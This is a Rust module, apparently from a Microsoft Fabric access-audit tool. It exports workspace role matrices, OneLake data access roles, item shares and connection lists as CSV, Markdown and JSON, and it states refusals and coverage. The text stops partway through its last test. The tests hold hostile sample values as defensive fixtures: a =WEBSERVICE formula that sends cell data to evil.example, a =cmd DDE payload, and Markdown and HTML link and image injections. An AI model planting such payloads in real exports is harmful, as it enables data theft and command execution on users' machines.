//! Access matrix and connection list export: CSV, Markdown and JSON, with
//! refusals and coverage stated so a partial read is never taken for the
//! whole picture. Values are the API's own words (role and type names), not
//! translated text, so an export can be read back. Every format names its
//! source and when it was observed; a CSV does so in `#` lines that are each
//! one quoted cell.

use serde_json::{Value, json};

use crate::access::{AccessFailure, AccessReport, AdminShares, Fetched, MatrixCell, access_matrix};
use crate::connections::{Connection, ConnectionUse, ConnectionsReport, UsageCoverage};
use crate::export::{
    ExportFormat, csv_field, csv_notice, failure_kind_word, md_cell, single_line, source_word,
};

const BYPASS_NOTE: &str = "Workspace Admins, Members and Contributors can read all OneLake data in the workspace; OneLake data access roles do not limit them.";

fn observed(at: chrono::DateTime<chrono::Utc>) -> String {
    at.to_rfc3339_opts(chrono::SecondsFormat::Secs, true)
}

fn cell_word(cell: &MatrixCell) -> &str {
    match cell {
        MatrixCell::Role(r) => r.api_name(),
        MatrixCell::NoRole => "",
        MatrixCell::Incomplete => "Incomplete",
        MatrixCell::NoPermission => "NoPermission",
        MatrixCell::NotChecked => "NotChecked",
    }
}

fn failure_text(f: &AccessFailure) -> String {
    let mut parts = Vec::new();
    if let Some(code) = &f.code {
        parts.push(code.clone());
    }
    if let Some(id) = &f.request_id {
        parts.push(format!("request id {id}"));
    }
    if parts.is_empty() {
        single_line(&f.message)
    } else {
        parts.join(", ")
    }
}

fn failure_json(f: &AccessFailure) -> Value {
    json!({
        "kind": failure_kind_word(f.kind),
        "code": f.code,
        "requestId": f.request_id,
        "message": f.message,
    })
}

fn fetched_status<T>(f: &Fetched<T>) -> &'static str {
    match f {
        Fetched::Ready { complete: true, .. } => "complete",
        Fetched::Ready {
            complete: false, ..
        } => "partial",
        Fetched::Failed(_) => "failed",
        Fetched::NotChecked => "notChecked",
    }
}

/// The whole matrix (every principal), OneLake data access roles and, when
/// read, item shares.
pub fn export_access(report: &AccessReport, format: ExportFormat) -> String {
    match format {
        ExportFormat::Csv => access_csv(report),
        ExportFormat::Markdown => access_markdown(report),
        ExportFormat::Json => access_json(report),
    }
}

/// What the admin item share read covered, for a scope line.
fn shares_coverage(shares: &AdminShares) -> String {
    match shares {
        AdminShares::Off => "item shares not read (Admin APIs off)".to_string(),
        AdminShares::Denied(f) => format!("item shares refused ({})", failure_text(f)),
        AdminShares::Read { items, total_items } => format!(
            "item shares read for {} of {} items",
            items.iter().filter(|i| i.shares.is_whole()).count(),
            total_items
        ),
    }
}

/// The scope line every access CSV opens with: complete or partial, when,
/// from what source and, when partial, what is missing.
fn access_scope(report: &AccessReport) -> String {
    let when = observed(report.observed_at);
    let source = source_word(report.source);
    if !report.is_partial() {
        return format!("Complete access observed {when}; source {source}");
    }
    let refused: Vec<String> = report
        .refused()
        .map(|(w, f)| format!("{} ({})", w.workspace_name, failure_text(f)))
        .collect();
    format!(
        "PARTIAL access observed {when}; source {source}; refused: {}; OneLake data access roles read for {} of {} lakehouses; {}",
        if refused.is_empty() {
            "none".to_string()
        } else {
            refused.join("; ")
        },
        report.onelake_whole(),
        report.lakehouses_total,
        shares_coverage(&report.shares)
    )
}

fn access_csv(report: &AccessReport) -> String {
    let m = access_matrix(report, "");
    // One quoted cell: a workspace name in it cannot start a cell of its own.
    let mut out = csv_notice(&access_scope(report));
    let mut header = vec![
        "principal_id".to_string(),
        "principal_name".to_string(),
        "principal_type".to_string(),
        "upn_or_app_id".to_string(),
    ];
    header.extend(m.columns.iter().map(|(_, name)| name.clone()));
    out.push_str(
        &header
            .iter()
            .map(|h| csv_field(h))
            .collect::<Vec<_>>()
            .join(","),
    );
    out.push_str("\r\n");
    for row in &m.rows {
        let p = &row.principal;
        let mut fields = vec![
            p.id.clone(),
            p.display_name.clone().unwrap_or_default(),
            p.principal_type.api_name().to_string(),
            p.detail().unwrap_or_default().to_string(),
        ];
        fields.extend(row.cells.iter().map(|c| cell_word(c).to_string()));
        out.push_str(
            &fields
                .iter()
                .map(|f| csv_field(f))
                .collect::<Vec<_>>()
                .join(","),
        );
        out.push_str("\r\n");
    }
    out
}

fn access_markdown(report: &AccessReport) -> String {
    let m = access_matrix(report, "");
    let mut out = String::from("# Fabric workspace access\n\n");
    out.push_str(&format!(
        "{} · observed {} · source {}\n\n",
        if report.is_partial() {
            "**Partial** access"
        } else {
            "Complete access"
        },
        observed(report.observed_at),
        source_word(report.source)
    ));
    out.push_str(&format!("> {BYPASS_NOTE}\n\n"));
    let refused: Vec<_> = report.refused().collect();
    if !refused.is_empty() {
        out.push_str("Refused workspaces:\n\n");
        for (w, f) in refused {
            out.push_str(&format!(
                "- {} `{}`: {}\n",
                md_cell(&w.workspace_name),
                single_line(&w.workspace_id).replace('`', ""),
                md_cell(&failure_text(f))
            ));
        }
        out.push('\n');
    }
    out.push_str("| Principal | Type |");
    for (_, name) in &m.columns {
        out.push_str(&format!(" {} |", md_cell(name)));
    }
    out.push_str("\n| --- | --- |");
    for _ in &m.columns {
        out.push_str(" --- |");
    }
    out.push('\n');
    for row in &m.rows {
        let p = &row.principal;
        out.push_str(&format!(
            "| {} | {} |",
            md_cell(p.display_name.as_deref().unwrap_or(&p.id)),
            md_cell(p.principal_type.api_name())
        ));
        for c in &row.cells {
            out.push_str(&format!(" {} |", md_cell(cell_word(c))));
        }
        out.push('\n');
    }
    out.push_str("\n## OneLake data access roles\n\n");
    out.push_str(&format!(
        "Checked {} of {} lakehouses; {} read in full.\n\n",
        report.onelake.len(),
        report.lakehouses_total,
        report.onelake_whole()
    ));
    for lh in &report.onelake {
        match &lh.roles {
            Fetched::Ready { value, .. } if value.is_empty() => out.push_str(&format!(
                "- {}: no data access roles\n",
                md_cell(&lh.item_name)
            )),
            Fetched::Ready { value, .. } => {
                for role in value {
                    let members: Vec<String> = role
                        .entra_members
                        .iter()
                        .map(|id| report.principal_name(id).unwrap_or(id).to_string())
                        .chain(
                            role.item_members
                                .iter()
                                .map(|m| format!("item permission {}", m.item_access.join("+"))),
                        )
                        .collect();
                    out.push_str(&format!(
                        "- {}: role {} grants {} on {} to {}\n",
                        md_cell(&lh.item_name),
                        md_cell(&role.name),
                        md_cell(&role.actions.join(", ")),
                        md_cell(&role.paths.join(", ")),
                        md_cell(&members.join(", "))
                    ));
                }
            }
            Fetched::Failed(f) => out.push_str(&format!(
                "- {}: not read ({})\n",
                md_cell(&lh.item_name),
                md_cell(&failure_text(f))
            )),
            Fetched::NotChecked => {
                out.push_str(&format!("- {}: not checked\n", md_cell(&lh.item_name)))
            }
        }
    }
    out.push_str("\n## Item shares (admin API)\n\n");
    match &report.shares {
        AdminShares::Off => out.push_str("Not read: Admin APIs were off.\n"),
        AdminShares::Denied(f) => out.push_str(&format!(
            "Not read: the admin API refused ({}).\n",
            md_cell(&failure_text(f))
        )),
        AdminShares::Read { items, total_items } => {
            out.push_str(&format!(
                "Checked {} of {} items.\n\n",
                items.len(),
                total_items
            ));
            for item in items {
                match &item.shares {
                    Fetched::Ready { value, .. } => {
                        for s in value {
                            let p = &s.principal;
                            let mut perms = s.permissions.clone();
                            perms.extend(s.additional_permissions.iter().cloned());
                            out.push_str(&format!(
                                "- {}: {} ({}) {}\n",
                                md_cell(&item.item_name),
                                md_cell(p.display_name.as_deref().unwrap_or(&p.id)),
                                md_cell(p.principal_type.api_name()),
                                md_cell(&perms.join(", "))
                            ));
                        }
                    }
                    Fetched::Failed(f) => out.push_str(&format!(
                        "- {}: not read ({})\n",
                        md_cell(&item.item_name),
                        md_cell(&failure_text(f))
                    )),
                    Fetched::NotChecked => {
                        out.push_str(&format!("- {}: not checked\n", md_cell(&item.item_name)))
                    }
                }
            }
        }
    }
    out
}

fn access_json(report: &AccessReport) -> String {
    let principal = |p: &crate::access::Principal| {
        json!({
            "id": p.id,
            "displayName": p.display_name,
            "type": p.principal_type.api_name(),
            "userPrincipalName": p.user_principal_name,
            "appId": p.app_id,
            "groupType": p.group_type,
        })
    };
    let workspaces: Vec<Value> = report
        .workspaces
        .iter()
        .map(|w| {
            json!({
                "id": w.workspace_id,
                "displayName": w.workspace_name,
                "status": fetched_status(&w.roles),
                "failure": w.roles.failure().map(failure_json),
                "roleAssignments": w.roles.ready().map(|list| list.iter().map(|a| json!({
                    "principal": principal(&a.principal),
                    "role": a.role.api_name(),
                })).collect::<Vec<_>>()),
            })
        })
        .collect();
    let onelake: Vec<Value> = report
        .onelake
        .iter()
        .map(|lh| {
            json!({
                "workspaceId": lh.item.workspace_id,
                "itemId": lh.item.item_id,
                "displayName": lh.item_name,
                "status": fetched_status(&lh.roles),
                "failure": lh.roles.failure().map(failure_json),
                "roles": lh.roles.ready().map(|list| list.iter().map(|r| json!({
                    "name": r.name,
                    "id": r.id,
                    "paths": r.paths,
                    "actions": r.actions,
                    "constrained": r.constrained,
                    "entraMembers": r.entra_members,
                    "itemMembers": r.item_members.iter().map(|m| json!({
                        "sourcePath": m.source_path,
                        "itemAccess": m.item_access,
                    })).collect::<Vec<_>>(),
                })).collect::<Vec<_>>()),
            })
        })
        .collect();
    let shares = match &report.shares {
        AdminShares::Off => json!({ "status": "off" }),
        AdminShares::Denied(f) => json!({ "status": "denied", "failure": failure_json(f) }),
        AdminShares::Read { items, total_items } => json!({
            "status": "read",
            "totalItems": total_items,
            "items": items.iter().map(|i| json!({
                "workspaceId": i.item.workspace_id,
                "itemId": i.item.item_id,
                "displayName": i.item_name,
                "type": i.item_type.api_name(),
                "status": fetched_status(&i.shares),
                "failure": i.shares.failure().map(failure_json),
                "access": i.shares.ready().map(|list| list.iter().map(|s| json!({
                    "principal": principal(&s.principal),
                    "permissions": s.permissions,
                    "additionalPermissions": s.additional_permissions,
                })).collect::<Vec<_>>()),
            })).collect::<Vec<_>>(),
        }),
    };
    let doc = json!({
        "observedAt": observed(report.observed_at),
        "source": source_word(report.source),
        "complete": !report.is_partial(),
        "note": BYPASS_NOTE,
        "workspaces": workspaces,
        "oneLakeDataAccessRoles": {
            "checked": report.onelake.len(),
            "lakehouses": report.lakehouses_total,
            "items": onelake,
        },
        "itemShares": shares,
    });
    serde_json::to_string_pretty(&doc).unwrap_or_default()
}

fn used_by<'a>(
    c: &Connection,
    uses: &'a [ConnectionUse],
    name_of: &'a dyn Fn(&crate::model::ResourceKey) -> String,
) -> Vec<(String, &'a ConnectionUse)> {
    uses.iter()
        .filter(|u| u.connection_id == c.id)
        .map(|u| (name_of(&u.item), u))
        .collect()
}

/// Connections with their gateway and "Used by" (ID in definition), plus
/// gateways. `name_of` names an item for the Used by column.
pub fn export_connections(
    report: &ConnectionsReport,
    uses: &[ConnectionUse],
    coverage: UsageCoverage,
    name_of: &dyn Fn(&crate::model::ResourceKey) -> String,
    format: ExportFormat,
) -> String {
    let empty = Vec::new();
    let connections = report.connections.ready().unwrap_or(&empty);
    let gateway_name = |c: &Connection| -> String {
        c.gateway_id
            .as_deref()
            .filter(|_| c.uses_gateway())
            .and_then(|id| report.gateway(id))
            .and_then(|g| g.display_name.clone())
            .unwrap_or_default()
    };
    let coverage_line = format!(
        "Used by: ID in definition; checked {} of {} definitions",
        coverage.checked, coverage.total
    );
    match format {
        ExportFormat::Csv => {
            let mut out = csv_notice(&format!(
                "Connections observed {}; source {}; {coverage_line}",
                observed(report.observed_at),
                source_word(report.source)
            ));
            if let Some(f) = report.connections.failure() {
                out.push_str(&csv_notice(&format!(
                    "Connections not read: {}",
                    failure_text(f)
                )));
            }
            if let Some(f) = report.gateways.failure() {
                out.push_str(&csv_notice(&format!(
                    "Gateways not read: {}",
                    failure_text(f)
                )));
            }
            out.push_str("connection_id,name,connection_type,connectivity,gateway_id,gateway_name,credential_type,privacy_level,used_by\r\n");
            for c in connections {
                let used: Vec<String> = used_by(c, uses, name_of)
                    .into_iter()
                    .map(|(name, u)| format!("{name} ({})", u.part_path))
                    .collect();
                let gateway_id = if c.uses_gateway() {
                    c.gateway_id.clone().unwrap_or_default()
                } else {
                    String::new()
                };
                let fields = [
                    c.id.clone(),
                    c.display_name.clone().unwrap_or_default(),
                    c.connection_type.clone().unwrap_or_default(),
                    c.connectivity.clone(),
                    gateway_id,
                    gateway_name(c),
                    c.credential_type.clone().unwrap_or_default(),
                    c.privacy_level.clone().unwrap_or_default(),
                    used.join("; "),
                ];
                out.push_str(
                    &fields
                        .iter()
                        .map(|f| csv_field(f))
                        .collect::<Vec<_>>()
                        .join(","),
                );
                out.push_str("\r\n");
            }
            out
        }
        ExportFormat::Markdown => {
            let mut out = String::from("# Fabric connections and gateways\n\n");
            out.push_str(&format!(
                "Observed {} · source {} · {coverage_line}\n\n",
                observed(report.observed_at),
                source_word(report.source)
            ));
            if let Some(f) = report.connections.failure() {
                out.push_str(&format!(
                    "Connections not read: {}\n\n",
                    md_cell(&failure_text(f))
                ));
            }
            out.push_str("| Name | Type | Connectivity | Gateway | Credential | Privacy | Used by | ID |\n| --- | --- | --- | --- | --- | --- | --- | --- |\n");
            for c in connections {
                let used: Vec<String> = used_by(c, uses, name_of)
                    .into_iter()
                    .map(|(name, _)| name)
                    .collect();
                out.push_str(&format!(
                    "| {} | {} | {} | {} | {} | {} | {} | {} |\n",
                    md_cell(c.display_name.as_deref().unwrap_or("")),
                    md_cell(c.connection_type.as_deref().unwrap_or("")),
                    md_cell(&c.connectivity),
                    md_cell(&gateway_name(c)),
                    md_cell(c.credential_type.as_deref().unwrap_or("")),
                    md_cell(c.privacy_level.as_deref().unwrap_or("")),
                    md_cell(&used.join(", ")),
                    md_cell(&c.id),
                ));
            }
            out.push_str("\n## Gateways\n\n");
            match &report.gateways {
                Fetched::Ready { value, .. } => {
                    out.push_str("| Name | Type | Version | Members | ID |\n| --- | --- | --- | --- | --- |\n");
                    for g in value {
                        out.push_str(&format!(
                            "| {} | {} | {} | {} | {} |\n",
                            md_cell(g.display_name.as_deref().unwrap_or("")),
                            md_cell(&g.gateway_type),
                            md_cell(g.version.as_deref().unwrap_or("")),
                            g.member_count
                                .map_or_else(|| "not reported".to_string(), |n| n.to_string()),
                            md_cell(&g.id),
                        ));
                    }
                }
                Fetched::Failed(f) => {
                    out.push_str(&format!("Not read: {}\n", md_cell(&failure_text(f))))
                }
                Fetched::NotChecked => out.push_str("Not checked.\n"),
            }
            out
        }
        ExportFormat::Json => {
            let list: Vec<Value> = connections
                .iter()
                .map(|c| {
                    json!({
                        "id": c.id,
                        "displayName": c.display_name,
                        "connectionType": c.connection_type,
                        "connectivityType": c.connectivity,
                        "gatewayId": c.gateway_id.as_ref().filter(|_| c.uses_gateway()),
                        "credentialType": c.credential_type,
                        "privacyLevel": c.privacy_level,
                        "usedBy": used_by(c, uses, name_of).into_iter().map(|(name, u)| json!({
                            "workspaceId": u.item.workspace_id,
                            "itemId": u.item.item_id,
                            "displayName": name,
                            "evidence": "ID in definition",
                            "part": u.part_path,
                        })).collect::<Vec<_>>(),
                    })
                })
                .collect();
            let gateways: Option<Vec<Value>> = report.gateways.ready().map(|list| {
                list.iter()
                    .map(|g| {
                        json!({
                            "id": g.id,
                            "displayName": g.display_name,
                            "type": g.gateway_type,
                            "version": g.version,
                            "numberOfMemberGateways": g.member_count,
                            "capacityId": g.capacity_id,
                            "virtualNetwork": g.virtual_network,
                        })
                    })
                    .collect()
            });
            let doc = json!({
                "observedAt": observed(report.observed_at),
                "source": source_word(report.source),
                "connectionsStatus": fetched_status(&report.connections),
                "connectionsFailure": report.connections.failure().map(failure_json),
                "gatewaysStatus": fetched_status(&report.gateways),
                "gatewaysFailure": report.gateways.failure().map(failure_json),
                "usageCoverage": { "checked": coverage.checked, "total": coverage.total },
                "connections": list,
                "gateways": gateways,
            });
            serde_json::to_string_pretty(&doc).unwrap_or_default()
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use chrono::{TimeZone, Utc};

    fn now() -> chrono::DateTime<Utc> {
        Utc.with_ymd_and_hms(2026, 12, 10, 9, 0, 0).unwrap()
    }

    #[test]
    fn access_exports_state_refusals_and_never_blank_a_refused_cell() {
        let sample = crate::sample_access::sample_access(now(), false);
        let csv = export_access(&sample, ExportFormat::Csv);
        assert!(csv.starts_with(
            "\"# PARTIAL access observed 2026-12-10T09:00:00Z; source SampleData; refused: "
        ));
        assert!(csv.contains("sample-request-0403-roles"));
        assert!(csv.contains("NoPermission"));
        assert!(csv.contains("\r\n"));
        let md = export_access(&sample, ExportFormat::Markdown);
        assert!(md.contains(BYPASS_NOTE));
        assert!(md.contains("Refused workspaces"));
        assert!(md.contains("Not read: Admin APIs were off."));
        let json: Value =
            serde_json::from_str(&export_access(&sample, ExportFormat::Json)).unwrap();
        assert_eq!(json["complete"], false);
        assert_eq!(json["itemShares"]["status"], "off");
        assert!(
            json["workspaces"]
                .as_array()
                .unwrap()
                .iter()
                .any(|w| w["status"] == "failed" && w["failure"]["requestId"].is_string())
        );
    }

    #[test]
    fn connection_exports_name_users_and_coverage() {
        let tenant = crate::sample::sample_tenant(now());
        let report = crate::sample_access::sample_connections(now());
        let decoded: Vec<_> = tenant
            .definitions
            .iter()
            .map(|(k, raw)| {
                (
                    k.clone(),
                    crate::definition::decode_definition(raw, 1 << 20),
                )
            })
            .collect();
        let defs: Vec<_> = decoded.iter().map(|(k, d)| (k.clone(), d)).collect();
        let conns = report.connections.ready().unwrap();
        let uses = crate::connections::connection_usage(conns, &defs);
        let coverage = crate::connections::usage_coverage(&tenant.inventory.items, &defs);
        let name_of = |k: &crate::model::ResourceKey| {
            tenant
                .inventory
                .item(k)
                .map(|i| i.display_name.clone())
                .unwrap_or_else(|| k.item_id.clone())
        };
        let csv = export_connections(&report, &uses, coverage, &name_of, ExportFormat::Csv);
        assert!(csv.starts_with(
            "# Connections observed 2026-12-10T09:00:00Z; source SampleData; Used by: ID in definition; checked"
        ));
        assert!(csv.contains("SilverIngest (pipeline-content.json)"));
        let md = export_connections(&report, &uses, coverage, &name_of, ExportFormat::Markdown);
        assert!(
            md.contains("not reported"),
            "unknown member count is never 0"
        );
        let json: Value = serde_json::from_str(&export_connections(
            &report,
            &uses,
            coverage,
            &name_of,
            ExportFormat::Json,
        ))
        .unwrap();
        let used: Vec<_> = json["connections"]
            .as_array()
            .unwrap()
            .iter()
            .filter(|c| !c["usedBy"].as_array().unwrap().is_empty())
            .collect();
        assert_eq!(used.len(), 1);
        assert_eq!(used[0]["usedBy"][0]["evidence"], "ID in definition");
        for c in json["connections"].as_array().unwrap() {
            assert!(c.get("credentialDetails").is_none());
        }
    }

    /// RFC 4180 records of `text`.
    fn records(text: &str) -> Vec<Vec<String>> {
        let (mut out, mut row, mut cell) = (Vec::new(), Vec::new(), String::new());
        let mut quoted = false;
        let mut chars = text.chars().peekable();
        while let Some(c) = chars.next() {
            match c {
                '"' if quoted && chars.peek() == Some(&'"') => {
                    chars.next();
                    cell.push('"');
                }
                '"' => quoted = !quoted,
                ',' if !quoted => row.push(std::mem::take(&mut cell)),
                '\r' if !quoted && chars.peek() == Some(&'\n') => {
                    chars.next();
                    row.push(std::mem::take(&mut cell));
                    out.push(std::mem::take(&mut row));
                }
                _ => cell.push(c),
            }
        }
        assert!(!quoted && cell.is_empty() && row.is_empty(), "ends on CRLF");
        out
    }

    /// What a spreadsheet would run: see `csv_field`.
    fn runs_as_formula(cell: &str) -> bool {
        cell.trim_start_matches(|c: char| c.is_whitespace() || c.is_control())
            .starts_with(['=', '+', '-', '@'])
            || cell.starts_with(['\t', '\r'])
    }

    fn assert_no_formula(csv: &str) {
        for record in records(csv) {
            for cell in &record {
                assert!(!runs_as_formula(cell), "{cell:?} in {record:?}");
            }
        }
    }

    const HOSTILE_REFUSED: &str = "Ops,=WEBSERVICE(\"http://evil.example/\"&B3),";

    /// The admin sample with names an attacker controls: a refused
    /// workspace, a read one, principals, a lakehouse, a role and a shared
    /// item.
    fn hostile_access() -> AccessReport {
        let mut r = crate::sample_access::sample_access(now(), true);
        r.workspaces[0].workspace_name = "@Sales, \"East\"".into();
        r.workspaces[2].workspace_name = HOSTILE_REFUSED.into();
        assert!(r.workspaces[2].roles.failure().is_some());
        if let Fetched::Ready { value, .. } = &mut r.workspaces[0].roles {
            value[0].principal.display_name =
                Some("=HYPERLINK(\"http://evil.example\",\"x\")".into());
            value[0].principal.user_principal_name = Some("+1@evil.example".into());
            value[1].principal.display_name = Some("[Re-auth](https://evil.example)".into());
            value[2].principal.display_name = Some("\t-2+3".into());
        }
        r.onelake[2].item_name = "<img src=x>".into();
        if let Fetched::Ready { value, .. } = &mut r.onelake[2].roles {
            value[1].name = "*boss*".into();
        }
        if let AdminShares::Read { items, .. } = &mut r.shares {
            items[0].item_name = "`x` <b>".into();
            if let Fetched::Ready { value, .. } = &mut items[0].shares {
                value[0].principal.display_name = Some("![p](https://evil.example/p.png)".into());
            }
        }
        r
    }

    #[test]
    fn hostile_names_cannot_start_a_formula_in_the_access_csv() {
        let csv = export_access(&hostile_access(), ExportFormat::Csv);
        let rows = records(&csv);
        assert_eq!(
            rows[0].len(),
            1,
            "the scope line is one cell: {:?}",
            rows[0]
        );
        assert!(rows[0][0].starts_with("# PARTIAL access"));
        assert!(rows[0][0].contains(HOSTILE_REFUSED), "kept as written");
        let width = rows[1].len();
        assert_eq!(
            &rows[1][..4],
            [
                "principal_id",
                "principal_name",
                "principal_type",
                "upn_or_app_id"
            ]
        );
        assert!(
            rows[1..].iter().all(|r| r.len() == width),
            "no name adds a cell"
        );
        assert_no_formula(&csv);
        for guarded in [
            "'@Sales, \"East\"",
            "'=HYPERLINK(\"http://evil.example\",\"x\")",
            "'+1@evil.example",
            "'\t-2+3",
        ] {
            assert!(rows.iter().flatten().any(|c| c == guarded), "{guarded:?}");
        }
    }

    #[test]
    fn hostile_names_are_inert_in_the_access_markdown() {
        let md = export_access(&hostile_access(), ExportFormat::Markdown);
        for live in ["[Re-auth](", "![p](", "<img", "<b>", "*boss*", "`x`"] {
            assert!(!md.contains(live), "{live} in\n{md}");
        }
        for escaped in [
            r"\[Re-auth\](https://evil.example)",
            r"!\[p\](https://evil.example/p.png)",
            "&lt;img src=x&gt;",
            r"\*boss\*",
            r"\`x\` &lt;b&gt;",
            r#"- Ops,=WEBSERVICE("http://evil.example/"&amp;B3), `"#,
        ] {
            assert!(md.contains(escaped), "{escaped} not in\n{md}");
        }
    }

    #[test]
    fn hostile_names_are_inert_in_connection_exports() {
        let tenant = crate::sample::sample_tenant(now());
        let mut report = crate::sample_access::sample_connections(now());
        let decoded: Vec<_> = tenant
            .definitions
            .iter()
            .map(|(k, raw)| {
                (
                    k.clone(),
                    crate::definition::decode_definition(raw, 1 << 20),
                )
            })
            .collect();
        let defs: Vec<_> = decoded.iter().map(|(k, d)| (k.clone(), d)).collect();
        let uses = crate::connections::connection_usage(report.connections.ready().unwrap(), &defs);
        assert!(!uses.is_empty());
        let coverage = crate::connections::usage_coverage(&tenant.inventory.items, &defs);
        if let Fetched::Ready { value, .. } = &mut report.connections {
            value[0].display_name = Some("=cmd|' /C calc'!A0".into());
            value[1].display_name = Some("[api](https://evil.example)".into());
            value[2].connection_type = Some("-SQL".into());
        }
        if let Fetched::Ready { value, .. } = &mut report.gateways {
            value[0].display_name = Some("<img src=x> | gw".into());
        }
        let name_of =
            |_: &crate::model::ResourceKey| "=1+1, [pipe](https://evil.example)".to_string();

        let csv = export_connections(&report, &uses, coverage, &name_of, ExportFormat::Csv);
        let rows = records(&csv);
        assert_eq!(rows[0].len(), 1);
        assert!(rows[1..].iter().all(|r| r.len() == 9), "{rows:?}");
        assert_no_formula(&csv);
        assert!(rows.iter().flatten().any(|c| c == "'=cmd|' /C calc'!A0"));
        assert!(rows.iter().flatten().any(|c| c == "'-SQL"));

        let md = export_connections(&report, &uses, coverage, &name_of, ExportFormat::Markdown);
        for live in ["[api](", "[pipe](", "<img"] {
            assert!(!md.contains(live), "{live} in\n{md}");
        }
        assert!(md.contains(r"\[api\](https://evil.example)"));
        assert!(md.contains(r"&lt;img src=x&gt; \| gw"));
        let table_lines = md.lines().filter(|l| l.starts_with("| ")).count();
        assert_eq!(
            table_lines,
            2 * (2 + 3),
            "two tables: header, rule and three rows each"
        );
    }

    fn denied() -> AccessFailure {
        AccessFailure {
            kind: crate::model::ListingFailure::NoAccess,
            code: Some("HTTP 403".into()),
            request_id: Some("adm-1".into()),
            message: "Forbidden: not a Fabric administrator (request id adm-1)".into(),
        }
    }

    #[test]
    fn each_admin_share_state_is_stated_in_every_format() {
        let total = crate::sample::sample_tenant(now()).inventory.items.len();
        let read = {
            let mut shares = crate::sample_access::sample_access(now(), true).shares;
            if let AdminShares::Read { items, .. } = &mut shares {
                let mut skipped = items[0].clone();
                skipped.item_name = "Skipped".into();
                skipped.shares = Fetched::NotChecked;
                items.push(skipped);
            }
            shares
        };
        struct Case {
            shares: AdminShares,
            status: &'static str,
            markdown: Vec<String>,
            csv: String,
        }
        let cases = [
            Case {
                shares: AdminShares::Off,
                status: "off",
                markdown: vec!["Not read: Admin APIs were off.".into()],
                csv: "; item shares not read (Admin APIs off)".into(),
            },
            Case {
                shares: AdminShares::Denied(denied()),
                status: "denied",
                markdown: vec![
                    "Not read: the admin API refused (HTTP 403, request id adm-1).".into(),
                ],
                csv: "; item shares refused (HTTP 403, request id adm-1)".into(),
            },
            Case {
                shares: read,
                status: "read",
                markdown: vec![
                    format!("Checked 4 of {total} items."),
                    "- Daily Revenue: Regional Managers (Group) Read".into(),
                    "- Daily Revenue: Ravi Menon (User) Read, Reshare".into(),
                    "- Sales: Regional Managers (Group) Read, Explore".into(),
                    "- Sales: not read (HTTP 403, request id sample-request-0403-admin)".into(),
                    "- Skipped: not checked".into(),
                ],
                csv: format!("; item shares read for 2 of {total} items"),
            },
        ];
        for case in cases {
            let mut report = crate::sample_access::sample_access(now(), false);
            report.shares = case.shares;
            let status = case.status;
            let md = export_access(&report, ExportFormat::Markdown);
            for line in &case.markdown {
                assert!(md.contains(line), "{status}: {line} not in\n{md}");
            }
            let csv = export_access(&report, ExportFormat::Csv);
            assert!(records(&csv)[0][0].ends_with(&case.csv), "{status}: {csv}");
            let json: Value =
                serde_json::from_str(&export_access(&report, ExportFormat::Json)).unwrap();
            assert_eq!(json["itemShares"]["status"], status);
            assert_eq!(json["complete"], false);
            match status {
                "denied" => {
                    assert_eq!(json["itemShares"]["failure"]["kind"], "NoAccess");
                    assert_eq!(json["itemShares"]["failure"]["requestId"], "adm-1");
                }
                "read" => {
                    assert_eq!(json["itemShares"]["totalItems"], total);
                    let statuses: Vec<&str> = json["itemShares"]["items"]
                        .as_array()
                        .unwrap()
                        .iter()
                        .map(|i| i["status"].as_str().unwrap())
                        .collect();
                    assert_eq!(statuses, ["complete", "complete", "failed", "notChecked"]);
                    assert_eq!(
                        json["itemShares"]["items"][0]["access"][1]["permissions"],
                        json!(["Read", "Reshare"])
                    );
                }
                _ => assert!(json["itemShares"].get("items").is_none()),
            }
        }
    }

    /// The sample cut down to what was read in full.
    fn complete_access() -> AccessReport {
        let mut r = crate::sample_access::sample_access(now(), false);
        r.workspaces.truncate(2);
        r.onelake.truncate(3);
        r.lakehouses_total = 3;
        r
    }

    #[test]
    fn a_complete_report_says_so_and_an_unread_lakehouse_makes_it_partial() {
        let complete = complete_access();
        let csv = export_access(&complete, ExportFormat::Csv);
        assert!(csv.starts_with(
            "# Complete access observed 2026-12-10T09:00:00Z; source SampleData\r\nprincipal_id,"
        ));
        let md = export_access(&complete, ExportFormat::Markdown);
        assert!(md.contains("Complete access · observed 2026-12-10T09:00:00Z · source SampleData"));
        assert!(md.contains("Checked 3 of 3 lakehouses; 3 read in full."));
        let json: Value =
            serde_json::from_str(&export_access(&complete, ExportFormat::Json)).unwrap();
        assert_eq!(json["complete"], true);
        assert_eq!(json["source"], "SampleData");

        let mut throttled = complete_access();
        throttled.onelake[1].roles = Fetched::NotChecked;
        let csv = export_access(&throttled, ExportFormat::Csv);
        assert!(
            records(&csv)[0][0]
                .contains("refused: none; OneLake data access roles read for 2 of 3 lakehouses;"),
            "{csv}"
        );
        let md = export_access(&throttled, ExportFormat::Markdown);
        assert!(md.contains("**Partial** access"));
        assert!(md.contains("Checked 3 of 3 lakehouses; 2 read in full."));
        let json: Value =
            serde_json::from_str(&export_access(&throttled, ExportFormat::Json)).unwrap();
        assert_eq!(json["complete"], false);
    }

    #[test]
    fn a_role_listing_that_stopped_early_exports_incomplete_not_blank() {
        let mut report = complete_access();
        if let Fetched::Ready { complete, .. } = &mut report.workspaces[0].roles {
            *complete = false;
        }
        let csv = export_access(&report, ExportFormat::Csv);
        let rows = records(&csv);
        let ravi = rows
            .iter()
            .find(|r| r.get(1).is_some_and(|n| n == "Ravi Menon"))
            .unwrap();
        assert_eq!(ravi[4..], ["Incomplete", "Viewer"]);
        let dana = rows
            .iter()
            .find(|r| r.get(1).is_some_and(|n| n == "Dana Whitfield"))
            .unwrap();
        assert_eq!(dana[4..], ["Admin", "Member"]);
        let md = export_access(&report, ExportFormat::Markdown);
        assert!(md.contains("| Ravi Menon | User | Incomplete | Viewer |"));
    }

    #[test]
    fn unread_connections_and_gateways_are_one_cell_notices() {
        let mut report = crate::sample_access::sample_connections(now());
        report.connections = Fetched::Failed(denied());
        report.gateways = Fetched::Failed(denied());
        let coverage = UsageCoverage {
            checked: 0,
            total: 0,
        };
        let name_of = |k: &crate::model::ResourceKey| k.item_id.clone();
        let csv = export_connections(&report, &[], coverage, &name_of, ExportFormat::Csv);
        let rows = records(&csv);
        assert_eq!(rows.len(), 4, "three notices and the header");
        assert!(rows[..3].iter().all(|r| r.len() == 1));
        assert_eq!(
            rows[1][0],
            "# Connections not read: HTTP 403, request id adm-1"
        );
        assert_eq!(
            rows[2][0],
            "# Gateways not read: HTTP 403, request id adm-1"
        );
        let json: Value = serde_json::from_str(&export_connections(
            &report,
            &[],
            coverage,
            &name_of,
            ExportFormat::Json,
        ))
